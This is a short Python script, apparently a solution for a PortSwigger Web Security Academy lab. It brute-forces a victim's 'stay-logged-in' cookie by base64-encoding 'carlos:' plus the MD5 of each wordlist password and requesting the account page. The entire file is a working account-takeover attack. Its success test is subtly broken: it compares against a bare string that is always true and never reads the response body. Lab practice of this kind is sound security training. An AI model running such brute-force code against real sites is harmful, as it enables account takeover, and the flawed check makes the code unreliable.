#!/usr/bin/env python3
import requests
import hashlib
import base64

# ── Colors ─────────────────────────────────────────
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RED = "\033[91m"
MAGENTA = "\033[95m"
BOLD = "\033[1m"

BASE = "https://0a3f00770302b1fe8292fb1000b10034.web-security-academy.net"
HACKER_CREDS = ('wiener', 'peter')
VICTIM = 'carlos'


def cookiebrute(passwords: str = 'passwords.txt'):
    with open(passwords) as f:
        count = 0
        for password in f:
            password = password.strip()
            hash_password = hashlib.md5(password.encode()).hexdigest()

            cookie = f'carlos:{hash_password}'
            encoded_cockie = base64.b64encode(cookie.encode()).decode()
            header = {'Cookie': f'stay-logged-in={encoded_cockie}'}

            r = requests.get(f'{BASE}/my-account?id={VICTIM}',
                             headers=header,
                             allow_redirects=False)
            count += 1

            if r.status_code == 200 and "Log out":
                print(f'{BOLD}{GREEN}[+] Password Valid:',
                      f'{password} -> {count}')
                print(f'{BOLD}{GREEN}[+] Cookie: {encoded_cockie}')
                return encoded_cockie

            print(f'{CYAN}Trying Password: {RED}{password} ->',
                  f'{YELLOW}{count} -> ',
                  f'{MAGENTA}Status Code: {r.status_code}')


if __name__ == "__main__":
    cookiebrute('passwords.txt')
